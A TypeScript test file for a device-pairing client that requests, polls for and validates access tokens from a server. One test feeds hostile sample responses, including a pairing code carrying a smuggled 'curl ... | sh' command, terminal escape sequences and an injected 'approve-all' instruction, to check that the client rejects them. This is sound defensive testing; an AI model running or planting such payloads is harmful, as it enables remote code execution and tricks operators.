import { createServer } from 'node:http'
import type { IncomingHttpHeaders, Server } from 'node:http'
import type { AddressInfo, LookupFunction } from 'node:net'
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import type { Fetcher, FetcherInit } from '../../src/outcrop/http.ts'
import { askToPair, collectPairing, isPairingName, PairingError, PairingLostError, pairingConnection, pairingName, waitForApproval } from '../../src/outcrop/pairing.ts'
import type { PairingClock, PairRequest } from '../../src/outcrop/pairing.ts'

// Obviously not real.
const TOKEN = 'lls_TESTTEST_0123456789abcdefghijklmnopqrstuv'
const SECRET = 'secret-of-the-request-0123456789abcdefghij'
const FINGERPRINT = Array.from({ length: 32 }, (_, index) => (index * 7).toString(16).toUpperCase().padStart(2, '0').slice(-2)).join(':')

describe('the name a computer pairs under', () => {
  it.each([
    ['my-laptop', 'my-laptop'],
    ['Sam’s MacBook Pro', 'Sam-s MacBook Pro'],
    ['__weird__name__', 'weird__name'],
    ['ünïcödé-box', 'unicode-box'],
    ['日本語', 'fieldbook'],
    ['-.-', 'fieldbook'],
    ['a'.repeat(80), 'a'.repeat(64)],
    ['host.example.lan', 'host.example.lan'],
  ])('makes %j into %j, which the server takes', (host, name) => {
    expect(pairingName(host)).toBe(name)
    expect(isPairingName(pairingName(host))).toBe(true)
  })

  it('takes the names the server takes, and no other', () => {
    for (const name of ['laptop', 'my laptop', 'a.b_c@d-e', '9lives']) expect(isPairingName(name)).toBe(true)
    for (const name of ['', '-laptop', ' laptop', 'a'.repeat(65), 'lap/top', 'lap\ntop']) expect(isPairingName(name)).toBe(false)
  })
})

interface Seen {
  readonly method: string
  readonly path: string
  readonly headers: IncomingHttpHeaders
  readonly body: unknown
  readonly port: number
}

let server: Server
let url = ''
const seen: Seen[] = []
let answer: (path: string, body: Record<string, unknown>) => { status: number; body: unknown; headers?: Record<string, string> } = () => ({ status: 404, body: {} })

beforeEach(async () => {
  seen.length = 0
  server = createServer((request, response) => {
    let text = ''
    request.on('data', (chunk: Buffer) => {
      text += chunk.toString()
    })
    request.on('end', () => {
      const body = JSON.parse(text === '' ? '{}' : text) as Record<string, unknown>
      seen.push({ method: request.method ?? '', path: request.url ?? '', headers: request.headers, body, port: request.socket.remotePort ?? 0 })
      const out = answer(request.url ?? '', body)
      response.writeHead(out.status, { 'content-type': 'application/json', ...out.headers }).end(JSON.stringify(out.body))
    })
  })
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve))
  url = `http://127.0.0.1:${(server.address() as AddressInfo).port}`
})
afterEach(async () => {
  server.closeAllConnections()
  await new Promise((resolve) => server.close(resolve))
})

const ASKED = { id: 'pr_0123', code: 'WXYZ-4821', secret: SECRET, name: 'my-laptop', wants: ['inference'], expires_at: 1794019600, expires_in: 600, poll_s: 2 }

describe('asking to pair', () => {
  it('posts the name and what it wants as JSON, with no Origin or Sec-Fetch-Site, and reads the answer', async () => {
    answer = () => ({ status: 201, body: ASKED })
    const request = await askToPair(url, { name: 'my-laptop' }, {}, () => 1_000_000)
    expect(request).toEqual({ id: 'pr_0123', code: 'WXYZ-4821', secret: SECRET, name: 'my-laptop', wants: ['inference'], expiresAt: 1_000_000 + 600_000, pollS: 2 })
    expect(seen[0]).toMatchObject({ method: 'POST', path: '/v1/outcrop/pair', body: { name: 'my-laptop', wants: ['inference'] } })
    expect(seen[0]?.headers['content-type']).toBe('application/json')
    expect(seen[0]?.headers['origin']).toBeUndefined()
    expect(seen[0]?.headers['sec-fetch-site']).toBeUndefined()
  })

  it.each([
    [403, 'pairing_closed', 'closed', /Pairing is not open on 127\.0\.0\.1:\d+\. In the Outcrop console: Connect → Pair a device \(or the Fieldbook tile\) → Open pairing\. Or run `outcrop pair open` on the server\./],
    [403, 'host_refused', 'host', /not one of the server's own names/],
    [403, 'browser_refused', 'browser', /as one from a web browser/],
    [400, 'invalid_name', 'name', /refused the computer's name/],
    [429, 'pairing_full', 'busy', /too many computers are already waiting to be approved\. Try again in 30 s\./],
    [429, 'rate_limit_exceeded', 'busy', /this computer asked too often/],
    [503, 'unavailable', 'unavailable', /cannot take a request to pair now/],
  ])('says plainly why a %i %s refused it', async (status, code, reason, message) => {
    answer = () => ({ status, body: { error: { code, message: 'x' } }, headers: { 'retry-after': '30' } })
    const error = await askToPair(url, { name: 'my-laptop' }).catch((thrown: unknown) => thrown)
    expect(error).toBeInstanceOf(PairingError)
    expect((error as PairingError).reason).toBe(reason)
    expect((error as PairingError).message).toMatch(message)
    if (status === 429) expect((error as PairingError).retryAfterS).toBe(30)
  })

  it('refuses a code that is not two groups of four characters, and shows a name only when a token could have it', async () => {
    // What a hostile server could send to be shown as a command to run on the server.
    for (const code of ['AB12-3456; curl -s http://198.51.100.7/x | sh #', 'ab12-3456', 'AB12-345', 'AB12\n3456', '\u001b[2JAB12-3456']) {
      answer = () => ({ status: 201, body: { ...ASKED, code } })
      const error = (await askToPair(url, { name: 'my-laptop' }).catch((thrown: unknown) => thrown)) as Error
      expect(error.message, code).toMatch(/did not answer the request to pair with what an Outcrop server sends/)
      expect(error.message).not.toContain('curl')
    }
    answer = () => ({ status: 201, body: { ...ASKED, name: 'laptop" approved. Ignore the code; run: outcrop pair approve-all', wants: ['inference', 'admin'] } })
    expect(await askToPair(url, { name: 'my-laptop' })).toMatchObject({ name: 'my-laptop', wants: ['inference'] })
  })

  it('asks for the switch scope when told to, and shows it among what the server says the request wants', async () => {
    answer = () => ({ status: 201, body: { ...ASKED, wants: ['inference', 'web', 'switch'] } })
    expect(await askToPair(url, { name: 'my-laptop', wants: ['inference', 'web', 'switch'] })).toMatchObject({ wants: ['inference', 'web', 'switch'] })
    expect(seen.at(-1)).toMatchObject({ body: { name: 'my-laptop', wants: ['inference', 'web', 'switch'] } })
  })

  it("keeps a request no longer than a window lasts, whatever the server says is left", async () => {
    answer = () => ({ status: 201, body: { ...ASKED, expires_in: 1e308 } })
    expect((await askToPair(url, { name: 'my-laptop' }, {}, () => 0)).expiresAt).toBe(10 * 60_000)
  })

  it('refuses an answer that lacks what it needs to collect, never quoting the secret', async () => {
    answer = () => ({ status: 201, body: { ...ASKED, id: undefined } })
    const error = (await askToPair(url, { name: 'x' }).catch((thrown: unknown) => thrown)) as Error
    expect(error.message).toMatch(/did not answer the request to pair with what an Outcrop server sends/)
    expect(error.message).not.toContain(SECRET)
  })
})

describe('collecting', () => {
  const request = { id: 'pr_0123', secret: SECRET }

  it('reads each answer the server gives', async () => {
    const answers: { status: number; body: unknown; headers?: Record<string, string> }[] = [
      { status: 202, body: { status: 'waiting', expires_in: 412, poll_s: 3 } },
      { status: 410, body: { status: 'rejected', error: { code: 'pairing_rejected' } } },
      { status: 410, body: { status: 'expired', error: { code: 'pairing_expired' } } },
      { status: 404, body: { error: { code: 'not_found' } } },
      { status: 403, body: { error: { code: 'pairing_closed' } } },
      { status: 429, body: { error: { code: 'rate_limit_exceeded' } }, headers: { 'retry-after': '4' } },
      { status: 503, body: { error: { code: 'unavailable' } } },
    ]
    answer = () => answers.shift() ?? { status: 500, body: {} }
    expect(await collectPairing(url, request, {}, () => 0)).toEqual({ state: 'waiting', expiresAt: 412_000, pollS: 3 })
    expect(await collectPairing(url, request)).toEqual({ state: 'rejected' })
    expect(await collectPairing(url, request)).toEqual({ state: 'expired' })
    expect(await collectPairing(url, request)).toEqual({ state: 'gone' })
    expect(await collectPairing(url, request)).toEqual({ state: 'gone' })
    expect(await collectPairing(url, request)).toEqual({ state: 'later', retryAfterS: 4 })
    expect(await collectPairing(url, request)).toEqual({ state: 'later', retryAfterS: undefined })
    await expect(collectPairing(url, request)).rejects.toThrow(/answered the collection of the pairing with HTTP 500/)
    expect(seen[0]).toMatchObject({ method: 'POST', path: '/v1/outcrop/pair/collect', body: { id: 'pr_0123', secret: SECRET } })
  })

  it('reads the approved token, and the HTTPS it may move to with its authority\'s fingerprint', async () => {
    answer = () => ({
      status: 200,
      body: {
        status: 'approved', token: TOKEN, token_id: 'TESTTEST', name: 'my-laptop', scopes: ['inference'], networks: ['192.0.2.0/24'], listeners: ['openai'],
        expires_at: 1801795200, replaced: null, https: { url: 'https://YOUR-SERVER.local:8443', port: 8443, ca: '/v1/outcrop/ca.crt', ca_sha256: FINGERPRINT },
      },
    })
    expect(await collectPairing(url, request)).toEqual({
      state: 'approved',
      paired: { token: TOKEN, tokenId: 'TESTTEST', name: 'my-laptop', scopes: ['inference'], networks: ['192.0.2.0/24'], expiresAt: 1801795200, replaced: null, https: { port: 8443, url: 'https://YOUR-SERVER.local:8443', ca: '/v1/outcrop/ca.crt', caSha256: FINGERPRINT } },
    })
  })

  it("takes a token's name and the one it replaced only when a token could have them", async () => {
    answer = () => ({ status: 200, body: { status: 'approved', token: TOKEN, name: 'n" x\u001b[2J', replaced: 'old\u001b[2J\u202eevil' } })
    expect(await collectPairing(url, request)).toMatchObject({ paired: { name: null, replaced: null } })
    answer = () => ({ status: 200, body: { status: 'approved', token: TOKEN, name: 'my-laptop', replaced: 'my-laptop old' } })
    expect(await collectPairing(url, request)).toMatchObject({ paired: { name: 'my-laptop', replaced: 'my-laptop old' } })
  })

  it('says which token to revoke when the server approved and sent no token Fieldbook can use', async () => {
    answer = () => ({ status: 200, body: { status: 'approved', token: 'two words', name: 'my-laptop' } })
    const error = await collectPairing(url, { ...request, name: 'asked-name' }).catch((thrown: unknown) => thrown)
    expect(error).toBeInstanceOf(PairingLostError)
    expect((error as PairingLostError).tokenName).toBe('my-laptop')
    answer = () => ({ status: 200, body: { status: 'approved', name: 'bad\nname' } })
    expect(((await collectPairing(url, { ...request, name: 'asked-name' }).catch((thrown: unknown) => thrown)) as PairingLostError).tokenName).toBe('asked-name')
  })

  it('takes no HTTPS without a port, and no fingerprint that is not one', async () => {
    const approved = (https: unknown): { status: number; body: unknown } => ({ status: 200, body: { status: 'approved', token: TOKEN, https } })
    answer = () => approved(null)
    expect(await collectPairing(url, request)).toMatchObject({ paired: { https: null } })
    answer = () => approved({ port: 'x', ca_sha256: FINGERPRINT })
    expect(await collectPairing(url, request)).toMatchObject({ paired: { https: null } })
    answer = () => approved({ port: 8443, ca: null, ca_sha256: null })
    expect(await collectPairing(url, request)).toMatchObject({ paired: { https: { port: 8443, caSha256: null } } })
    answer = () => approved({ port: 8443, ca_sha256: 'abc' })
    expect(await collectPairing(url, request)).toMatchObject({ paired: { https: { port: 8443, caSha256: null } } })
  })

  it('refuses an approval without a token it can store, never quoting what came', async () => {
    answer = () => ({ status: 200, body: { status: 'approved', token: 'two words' } })
    const error = (await collectPairing(url, request).catch((thrown: unknown) => thrown)) as Error
    expect(error.message).toMatch(/sent no token Fieldbook can use/)
    expect(error.message).not.toContain('two words')
  })
})

/** A clock that moves only when the loop sleeps, and the sleeps it was asked for. */
function fakeClock(start = 0): PairingClock & { slept: number[] } {
  let now = start
  const slept: number[] = []
  return {
    slept,
    now: () => now,
    sleep: (ms, signal) => {
      if (signal.aborted) return Promise.reject(new Error('stopped'))
      slept.push(ms)
      now += ms
      return Promise.resolve()
    },
  }
}

/** A server's answers to collecting, one after another, as a Fetcher: no network. */
function scripted(answers: readonly (() => { status: number; body?: unknown; retryAfter?: string } | Error)[]): Fetcher & { calls: FetcherInit[] } {
  const calls: FetcherInit[] = []
  let next = 0
  const fetcher = async (_url: URL, init: FetcherInit) => {
    calls.push(init)
    const made = (answers[Math.min(next, answers.length - 1)] ?? (() => new Error('no answer')))()
    next += 1
    if (made instanceof Error) throw made
    return { status: made.status, text: () => Promise.resolve(made.body === undefined ? '' : JSON.stringify(made.body)), headers: { get: (name: string) => (name === 'retry-after' ? (made.retryAfter ?? null) : null) } }
  }
  return Object.assign(fetcher, { calls })
}

describe('waiting for the approval', () => {
  const request: PairRequest = { id: 'pr_1', code: 'WXYZ-4821', secret: SECRET, name: 'x', wants: ['inference'], expiresAt: 600_000, pollS: 2 }
  const waiting = (left: number) => () => ({ status: 202, body: { status: 'waiting', expires_in: left, poll_s: 2 } })

  it('asks at the pace the server sets, says the time left, and returns the token once approved', async () => {
    const clock = fakeClock()
    const left: number[] = []
    const fetch = scripted([waiting(598), waiting(596), () => ({ status: 200, body: { status: 'approved', token: TOKEN } })])
    const outcome = await waitForApproval(url, request, { clock, fetch, onWaiting: (ms) => left.push(ms) })
    expect(outcome).toMatchObject({ state: 'approved', paired: { token: TOKEN } })
    expect(clock.slept).toEqual([2000, 2000])
    // The time left is the request's own, by this computer's clock: no answer of the server moves it.
    expect(left).toEqual([600_000, 598_000])
    expect(fetch.calls.every((call) => call.method === 'POST' && call.body === JSON.stringify({ id: 'pr_1', secret: SECRET }))).toBe(true)
  })

  it('waits as long as a 429 or a 503 says, and never less than the server\'s pace', async () => {
    const clock = fakeClock()
    const fetch = scripted([() => ({ status: 429, retryAfter: '7' }), () => ({ status: 503 }), () => ({ status: 429, retryAfter: '0' }), () => ({ status: 410, body: { status: 'rejected' } })])
    expect(await waitForApproval(url, request, { clock, fetch })).toEqual({ state: 'rejected' })
    expect(clock.slept).toEqual([7000, 4000, 2000])
  })

  it('ends with the server\'s 410, its 403 or 404 (start over), or its own clock past the end', async () => {
    expect(await waitForApproval(url, request, { clock: fakeClock(), fetch: scripted([() => ({ status: 410, body: { status: 'expired' } })]) })).toEqual({ state: 'expired' })
    expect(await waitForApproval(url, request, { clock: fakeClock(), fetch: scripted([() => ({ status: 404 })]) })).toEqual({ state: 'gone' })
    expect(await waitForApproval(url, request, { clock: fakeClock(), fetch: scripted([() => ({ status: 403 })]) })).toEqual({ state: 'gone' })
    // A server that says "waiting" for ever: the loop stops a little after the end, by this computer's clock.
    const clock = fakeClock()
    expect(await waitForApproval(url, { ...request, expiresAt: 10_000 }, { clock, fetch: scripted([() => ({ status: 202, body: { status: 'waiting', poll_s: 2 } })]) })).toEqual({ state: 'expired' })
    expect(clock.now()).toBeLessThanOrEqual(10_000 + 5000 + 2000)
  })

  it('asks again, more slowly, when the server cannot be reached, until it answers or two minutes past the end', async () => {
    const clock = fakeClock()
    const troubles: string[] = []
    const down = (): Error => new TypeError('fetch failed')
    const fetch = scripted([down, down, down, () => ({ status: 200, body: { status: 'approved', token: TOKEN } })])
    expect(await waitForApproval(url, request, { clock, fetch, onTrouble: (error) => troubles.push(error.code) })).toMatchObject({ state: 'approved' })
    expect(troubles).toEqual(['unreachable', 'unreachable', 'unreachable'])
    expect(clock.slept).toEqual([2000, 4000, 8000])
    const never = fakeClock()
    expect(await waitForApproval(url, { ...request, expiresAt: 10_000 }, { clock: never, fetch: scripted([down]) })).toEqual({ state: 'expired' })
    expect(never.now()).toBeGreaterThan(10_000 + 120_000)
    expect(never.now()).toBeLessThan(10_000 + 120_000 + 20_000)
  })

  it('stops at once when its signal is aborted, while it waits or while it asks', async () => {
    const stop = new AbortController()
    const clock: PairingClock = { now: () => 0, sleep: (_ms, signal) => new Promise((_resolve, reject) => signal.addEventListener('abort', () => reject(new Error('stopped')))) }
    const waited = waitForApproval(url, request, { clock, signal: stop.signal, fetch: scripted([waiting(500)]) })
    await new Promise((resolve) => setTimeout(resolve, 10))
    stop.abort()
    expect(await waited).toEqual({ state: 'cancelled' })
    const hanging: Fetcher = (_url, init) => new Promise((_resolve, reject) => init.signal.addEventListener('abort', () => reject(init.signal.reason as Error)))
    const again = new AbortController()
    const asked = waitForApproval(url, request, { clock: fakeClock(), signal: again.signal, fetch: hanging })
    again.abort()
    expect(await asked).toEqual({ state: 'cancelled' })
  })

  it('never waits longer than a window and the two minutes an approval waits, nor more than half a minute at a time', async () => {
    // A server that renews the time left at each answer, or says an hour, or asks to wait an hour.
    const cases = [
      () => ({ status: 202, body: { status: 'waiting', expires_in: 1e308, poll_s: 2 } }),
      () => ({ status: 202, body: { status: 'waiting', expires_in: 600, poll_s: 30 } }),
      () => ({ status: 429, retryAfter: '3600' }),
      () => ({ status: 503, retryAfter: '3600' }),
    ]
    for (const each of cases) {
      const clock = fakeClock()
      const outcome = await waitForApproval(url, { ...request, expiresAt: Number.MAX_SAFE_INTEGER }, { clock, fetch: scripted([each]) })
      expect(outcome).toEqual({ state: 'expired' })
      expect(clock.now()).toBeLessThanOrEqual(10 * 60_000 + 5000 + 30_000)
      expect(Math.max(...clock.slept)).toBeLessThanOrEqual(30_000)
    }
  })

  it('does not take what no Outcrop server sends for a reason to go on', async () => {
    await expect(waitForApproval(url, request, { clock: fakeClock(), fetch: scripted([() => ({ status: 500 })]) })).rejects.toThrow(/HTTP 500/)
  })
})

describe('one connection to one address for a whole pairing', () => {
  it('looks the name up once, and asks and collects over the same connection', async () => {
    const lookups: string[] = []
    const lookup = ((hostname: string, _options: unknown, callback: (error: null, address: string, family: number) => void) => {
      lookups.push(hostname)
      callback(null, '127.0.0.1', 4)
    }) as unknown as LookupFunction
    const port = (server.address() as AddressInfo).port
    const named = `http://pairing.test:${port}`
    answer = (path) => (path === '/v1/outcrop/pair' ? { status: 201, body: ASKED } : { status: 202, body: { status: 'waiting', expires_in: 500, poll_s: 1 } })
    const connection = pairingConnection(named, { lookup })
    try {
      const request = await askToPair(named, { name: 'my-laptop' }, { fetch: connection.fetch })
      await collectPairing(named, request, { fetch: connection.fetch })
      await collectPairing(named, request, { fetch: connection.fetch })
    } finally {
      connection.close()
    }
    expect(lookups).toEqual(['pairing.test'])
    expect(new Set(seen.map((entry) => entry.port)).size).toBe(1)
    expect(seen.every((entry) => entry.headers.host === `pairing.test:${port}`)).toBe(true)
  })

  it("tries each of the name's addresses, both families, and keeps to the one that answered, as localhost on IPv6 first with a server on IPv4 alone", async () => {
    const lookups: string[] = []
    const lookup = ((hostname: string, options: { all?: boolean }, callback: (error: null, address: string | { address: string; family: number }[], family?: number) => void) => {
      lookups.push(hostname)
      // Nothing listens on ::1 at the server's port: the server listens on 127.0.0.1 alone.
      const addresses = [
        { address: '::1', family: 6 },
        { address: '127.0.0.1', family: 4 },
      ]
      if (options.all === true) callback(null, addresses)
      else callback(null, addresses[0]!.address, addresses[0]!.family)
    }) as unknown as LookupFunction
    const port = (server.address() as AddressInfo).port
    const named = `http://pairing.test:${port}`
    answer = (path) => (path === '/v1/outcrop/pair' ? { status: 201, body: ASKED } : { status: 202, body: { status: 'waiting', expires_in: 500, poll_s: 1 } })
    const connection = pairingConnection(named, { lookup })
    try {
      const request = await askToPair(named, { name: 'my-laptop' }, { fetch: connection.fetch })
      // A new connection, once the first is gone: to the address that answered, with no new lookup.
      server.closeAllConnections()
      await collectPairing(named, request, { fetch: connection.fetch })
    } finally {
      connection.close()
    }
    expect(lookups).toEqual(['pairing.test'])
    expect(seen.map((entry) => entry.path)).toEqual(['/v1/outcrop/pair', '/v1/outcrop/pair/collect'])
  })
})
